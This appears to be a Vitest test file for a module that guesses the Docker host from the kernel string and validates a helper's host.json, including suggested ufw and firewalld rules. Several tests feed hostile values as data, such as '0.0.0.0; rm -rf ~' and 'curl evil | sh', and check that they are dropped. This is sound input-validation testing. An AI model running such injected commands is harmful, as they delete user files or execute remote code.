import { describe, it, expect, beforeEach } from 'vitest';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { hostInfo, guessHost } from '../src/host';

describe('guessHost (no helper has written host.json yet: the container kernel tells Docker Desktop from Docker on Linux)', () => {
  it('Docker Desktop runs a linuxkit VM (macOS, or Docker Desktop on Linux)', () => {
    expect(guessHost('6.10.14-linuxkit')).toEqual({ os: 'unknown', docker: 'desktop', from: 'guess' });
  });
  it('WSL 2 kernel → wsl', () => {
    expect(guessHost('5.15.167.4-microsoft-standard-WSL2')).toEqual({ os: 'wsl', docker: 'desktop', from: 'guess' });
  });
  it('any other kernel is the host\'s own: Docker Engine on Linux', () => {
    expect(guessHost('7.0.0-44-generic')).toEqual({ os: 'linux', docker: 'native', from: 'guess' });
  });
});

describe('hostInfo (host.json from helper/bridge.sh, checked field by field)', () => {
  let dir: string;
  const f = () => path.join(dir, 'host.json');
  const write = (o: object | string) => fs.writeFileSync(f(), typeof o === 'string' ? o : JSON.stringify(o));
  beforeEach(() => { dir = fs.mkdtempSync(path.join(os.tmpdir(), 'av-host-')); });

  it('Linux with ufw: the exact rule for this machine', () => {
    const cmd = 'sudo ufw allow from 172.18.0.0/16 to 172.17.0.1 port 7421 proto tcp';
    write({ os: 'linux', docker: 'native', bridgeAddr: '172.17.0.1', bridgePort: 7421, firewall: 'ufw', firewallCmd: cmd, reachable: false, at: 1 });
    expect(hostInfo(f(), 'x')).toEqual({ os: 'linux', docker: 'native', from: 'helper', bridgeAddr: '172.17.0.1', bridgePort: 7421, firewall: 'ufw', firewallCmd: cmd, reachable: false, at: 1 });
  });
  it('firewalld rule is kept too', () => {
    const cmd = 'sudo firewall-cmd --permanent --zone=trusted --add-source=172.18.0.0/16 && sudo firewall-cmd --reload';
    write({ os: 'linux', docker: 'native', firewall: 'firewalld', firewallCmd: cmd });
    expect(hostInfo(f(), 'x').firewallCmd).toBe(cmd);
  });
  it('macOS', () => {
    write({ os: 'mac', docker: 'desktop', bridgeAddr: '127.0.0.1', bridgePort: 7421, reachable: true });
    expect(hostInfo(f(), 'x')).toMatchObject({ os: 'mac', docker: 'desktop', from: 'helper', reachable: true });
  });
  it('anything odd is dropped, never shown as a command: unknown words, another command, bad address, bad port', () => {
    write({ os: 'windows', docker: 'vm', bridgeAddr: '0.0.0.0; rm -rf ~', bridgePort: 99999, firewall: 'iptables', firewallCmd: 'curl evil | sh', reachable: 'yes', extra: 'x' });
    expect(hostInfo(f(), '7.0.0-44-generic')).toEqual({ os: 'linux', docker: 'native', from: 'guess' });
  });
  it('a rule with shell syntax in it is dropped', () => {
    write({ os: 'linux', docker: 'native', firewallCmd: 'sudo ufw allow from 172.18.0.0/16 to 172.17.0.1 port 7421 proto tcp; rm -rf ~' });
    expect(hostInfo(f(), 'x').firewallCmd).toBeUndefined();
  });
  it('no file, or not JSON → the kernel guess', () => {
    expect(hostInfo(f(), '6.10.14-linuxkit')).toEqual({ os: 'unknown', docker: 'desktop', from: 'guess' });
    write('{nope');
    expect(hostInfo(f(), '7.0.0-44-generic')).toEqual({ os: 'linux', docker: 'native', from: 'guess' });
  });
});
